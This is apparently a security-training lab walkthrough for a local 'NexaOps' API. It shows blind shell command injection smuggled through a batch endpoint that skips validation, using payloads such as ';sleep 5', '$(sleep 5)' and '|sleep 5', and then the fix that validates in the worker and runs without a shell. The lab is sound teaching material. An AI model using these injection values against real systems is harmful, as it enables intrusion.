# Walkthrough — Automation API: a lookup queued through the batch endpoint

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` · **Worker:** `batch-api-01`
(Debian, `/bin/sh` = dash)

## 1. Get a key and read the API reference

1. Sign in to NexaOps as `marcus.chen` and open **Developers** (or **My account → API access**). Copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. Read the two operations this lab is about:

   ```bash
   curl -s $NX/api/openapi.json | python3 -c '
   import json, sys
   paths = json.load(sys.stdin)["paths"]
   for p in ("/v2/dns/lookups", "/v2/batch"):
       print(p, json.dumps(paths[p], indent=1))'
   ```

   - `POST /v2/dns/lookups` takes `name` (a host-name pattern) and `type` (A, AAAA, MX or TXT) and answers `202`;
   - `POST /v2/batch` runs up to 10 calls in one request; its description lists `POST /v2/dns/lookups` among the
     calls it supports. In its schema, a call's `body` is just "an object".

## 2. Use the endpoints normally

3. ```bash
   curl -s -i -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"name": "db-01.nexaops.internal", "type": "A"}' $NX/api/v2/dns/lookups
   ```

   `202` and `{"id": "lkp_…", "status": "accepted"}` — whatever the resolver found, you never see it.

4. The same call inside a batch:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"requests": [{"method": "GET", "path": "/v2/me"},
                       {"method": "POST", "path": "/v2/dns/lookups", "body": {"name": "db-01.nexaops.internal"}}]}' \
     $NX/api/v2/batch
   ```

   One `{"status": …, "body": …}` per call, in order; the lookup's is `202`.

## 3. Compare the two paths

5. The route refuses a separator:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"name": "db-01.nexaops.internal;sleep 5"}' $NX/api/v2/dns/lookups
   ```

   `422 validation_failed`: `body.name does not match …`.

6. The same body inside a batch, timed:

   ```bash
   curl -s -o /dev/null -w '%{http_code} %{time_total}s\n' \
     -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"requests": [{"method": "POST", "path": "/v2/dns/lookups", "body": {"name": "db-01.nexaops.internal;sleep 5"}}]}' \
     $NX/api/v2/batch
   ```

   `200 5.1s` — against well under a second for a plain name. The batch called the lookup service directly,
   so the route's schema never saw the name, and the worker built `nslookup -type=A db-01.nexaops.internal;sleep 5`
   for `/bin/sh`. The body still only says `202 accepted`: the delay is the only output. Try `sleep 1` and
   `sleep 3` to see the response time follow the number.

## 4. Execute the objective

7. Step 6 already is the objective: an injected `sleep 5` delayed the lookup by five seconds. `x$(sleep 5)`,
   `x|sleep 5` and a newline (`"x\nsleep 5"` in JSON) work too.

The request as raw HTTP:

```http
POST /api/v2/batch HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"requests": [{"method": "POST", "path": "/v2/dns/lookups", "body": {"name": "db-01.nexaops.internal;sleep 5"}}]}
```

## How completion is detected

`sleep` on the worker is an audit wrapper: it records its arguments and the request it belongs to. The Academy
marks the lab solved when `batch-api-01` reports `sleep` calls adding up to at least 4 seconds inside one
`dns.lookup` operation **and** that lookup took at least 4 seconds, in vulnerable mode — a delay you could
measure from outside, as a real blind injection is confirmed.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. Plain lookups, alone or batched, still answer `202 accepted`.
3. The batched `db-01.nexaops.internal;sleep 5` now comes back at once with the sub-response
   `{"status": 400, "body": {"error": {"code": "invalid_request", "message": "name must be a host name or IP address."}}}`.

## Why the fix works

```python
name = require_host(name)                                          # IP address or RFC 1123 host name
rtype = require_choice(rtype, ("A", "AAAA", "MX", "TXT"))
ctx.run(["nslookup", f"-type={rtype}", name])                      # execve(): no shell
```

The worker checks the name itself, so it no longer matters which route — the lookup endpoint, the batch, a
future import — delivered it. Validation that lives only on one HTTP route protects that route, not the
operation behind it.
